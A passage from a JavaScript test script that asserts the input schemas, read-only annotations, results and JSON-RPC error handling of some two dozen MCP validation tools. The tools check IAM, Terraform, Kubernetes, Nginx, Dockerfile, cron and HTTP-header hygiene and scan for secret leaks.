assert.equal(iamTool.inputSchema.additionalProperties,false)
assert.equal(iamTool.annotations.readOnlyHint,true)
assert.deepEqual(iamOk.result.structuredContent,iamResult)
assert.equal(iamBad.result.isError,true)
const openapiTool = list.result.tools.find(t=>t.name==='openapicheck')
assert.deepEqual(openapiTool.inputSchema.required,['spec'])
assert.equal(openapiTool.inputSchema.additionalProperties,false)
assert.equal(openapiTool.annotations.readOnlyHint,true)
assert.deepEqual(openapiOk.result.structuredContent,openapiResult)
assert.equal(openapiBad.result.isError,true)
const tfTool = list.result.tools.find(t=>t.name==='tfcheck')
assert.deepEqual(tfTool.inputSchema.required,['config'])
assert.equal(tfTool.inputSchema.additionalProperties,false)
assert.equal(tfTool.annotations.readOnlyHint,true)
assert.deepEqual(tfOk.result.structuredContent,tfResult)
assert.equal(tfBad.result.isError,true)
const k8sTool = list.result.tools.find(t=>t.name==='k8scheck')
assert.deepEqual(k8sTool.inputSchema.required,['manifest'])
assert.equal(k8sTool.inputSchema.additionalProperties,false)
assert.equal(k8sTool.annotations.readOnlyHint,true)
assert.deepEqual(k8sOk.result.structuredContent,k8sResult)
assert.equal(k8sBad.result.isError,true)
const sqlTool = list.result.tools.find(t=>t.name==='sqlcheck')
assert.deepEqual(sqlTool.inputSchema.required,['sql'])
assert.equal(sqlTool.inputSchema.additionalProperties,false)
assert.equal(sqlTool.annotations.readOnlyHint,true)
assert.deepEqual(sqlOk.result.structuredContent,sqlResult)
assert.equal(sqlBad.result.isError,true)
const nginxTool = list.result.tools.find(t=>t.name==='nginxcheck')
assert.deepEqual(nginxTool.inputSchema.required,['config'])
assert.equal(nginxTool.inputSchema.additionalProperties,false)
assert.equal(nginxTool.annotations.readOnlyHint,true)
assert.deepEqual(nginxOk.result.structuredContent,nginxResult)
assert.equal(nginxBad.result.isError,true)
const composeTool = list.result.tools.find(t=>t.name==='composecheck')
assert.deepEqual(composeTool.inputSchema.required,['compose'])
assert.equal(composeTool.inputSchema.additionalProperties,false)
assert.equal(composeTool.annotations.readOnlyHint,true)
assert.deepEqual(composeOk.result.structuredContent,composeResult)
assert.equal(composeBad.result.isError,true)
const workflowTool = list.result.tools.find(t=>t.name==='workflowcheck')
assert.deepEqual(workflowTool.inputSchema.required,['workflow'])
assert.equal(workflowTool.inputSchema.additionalProperties,false)
assert.equal(workflowTool.annotations.readOnlyHint,true)
assert.deepEqual(workflowOk.result.structuredContent,workflowResult)
assert.equal(workflowBad.result.isError,true)
const pkgTool = list.result.tools.find(t=>t.name==='pkgcheck')
assert.deepEqual(pkgTool.inputSchema.required,['manifest'])
assert.equal(pkgTool.inputSchema.additionalProperties,false)
assert.equal(pkgTool.annotations.readOnlyHint,true)
assert.deepEqual(pkgOk.result.structuredContent,pkgResult)
assert.equal(pkgBad.result.isError,true)
const dockerTool = list.result.tools.find(t=>t.name==='dockercheck')
assert.deepEqual(dockerTool.inputSchema.required,['dockerfile'])
assert.equal(dockerTool.inputSchema.additionalProperties,false)
assert.equal(dockerTool.annotations.readOnlyHint,true)
assert.deepEqual(dockerOk.result.structuredContent,dockerResult)
assert.equal(dockerBad.result.isError,true)
const cronTool = list.result.tools.find(t=>t.name==='croncheck')
assert.deepEqual(cronTool.inputSchema.required,['schedule'])
assert.equal(cronTool.inputSchema.additionalProperties,false)
assert.equal(cronTool.annotations.readOnlyHint,true)
assert.deepEqual(cronOk.result.structuredContent,cronResult)
assert.equal(cronBad.result.isError,true)
const leakTool = list.result.tools.find(t=>t.name==='leakcheck')
assert.deepEqual(leakTool.inputSchema.required,['text'])
assert.equal(leakTool.inputSchema.additionalProperties,false)
assert.equal(leakTool.annotations.readOnlyHint,true)
assert.deepEqual(leakOk.result.structuredContent,leakResult)
assert.equal(leakBad.result.isError,true)
const headerTool = list.result.tools.find(t=>t.name==='headercheck')
assert.deepEqual(headerTool.inputSchema.required,['headers'])
assert.equal(headerTool.inputSchema.additionalProperties,false)
assert.equal(headerTool.annotations.readOnlyHint,true)
assert.deepEqual(headerOk.result.structuredContent,headerResult)
assert.equal(headerBad.result.isError,true)
const envTool = list.result.tools.find(t=>t.name==='envdiff')
assert.deepEqual(envTool.inputSchema.required,['before','after'])
assert.equal(envTool.inputSchema.additionalProperties,false)
assert.equal(envTool.annotations.readOnlyHint,true)
assert.deepEqual(envOk.result.structuredContent,envResult)
assert.equal(envBad.result.isError,true)
const demoTool = list.result.tools.find(t=>t.name==='demozero')
assert.deepEqual(demoTool.inputSchema.required,['manifest'])
assert.equal(demoTool.inputSchema.additionalProperties,false)
assert.equal(demoTool.annotations.readOnlyHint,true)
assert.deepEqual(demoOk.result.structuredContent,demoResult)
assert.equal(demoBad.result.isError,true)
const pilot = list.result.tools.find(t=>t.name==='pilotzero')
assert.deepEqual(pilot.inputSchema.required,['flow'])
assert.equal(pilot.annotations.readOnlyHint,true)
assert.deepEqual(tourResult.result.structuredContent,result)
assert.deepEqual(timedResult.result.structuredContent,timing)
assert.equal(tourError.result.isError,true)
const schema = list.result.tools.find(t=>t.name==='csvdiff').inputSchema
assert.deepEqual(schema.required,['before','after','key'])
assert.equal(schema.properties.ignoreColumns.type,'string')
assert.deepEqual(scopedResult.result.structuredContent,scoped)
assert.equal(schema.properties.secondKey.type,'string')
assert.equal(schema.properties.secondKey.maxLength,128)
assert.deepEqual(pairResult.result.structuredContent,byPair)
assert.equal(pairError.result.isError,true)
assert.equal(billing.result.structuredContent.counts.conflict,1)
assert.deepEqual(diff.result.structuredContent,changes)
assert.equal(JSON.parse(sign.result.content[0].text).state,'approved')
assert.equal(bad.result.isError,true)
assert.equal(missing.error.code,-32602)
assert.equal(unknown.error.code,-32601)
assert.equal(malformed.error.code,-32700)
assert.equal(oversize.error.code,-32600)
assert.deepEqual(ping,{jsonrpc:'2.0',id:'still-alive',result:{}})
console.log('PASS twenty-four CLI and MCP tools, DNS zone hygiene validation, GraphQL SDL schema validation, systemd unit security validation, OpenSSH config hardening validation, IAM policy hygiene validation, OpenAPI/Swagger spec hygiene validation, Terraform HCL/.tf.json hygiene validation, Kubernetes manifest hygiene validation, SQL migration hygiene validation, Nginx config hygiene validation, Docker Compose hygiene validation, GitHub Actions workflow hygiene validation, package.json manifest hygiene validation, Dockerfile hygiene validation, cron schedule validation, secret leak scanning, HTTP header hygiene validation, webhook delivery log validation, env drift validation, image-free demo validation, tour validation, paired CSV keys, review receipts, redaction, size limits, malformed inputs and protocol recovery')
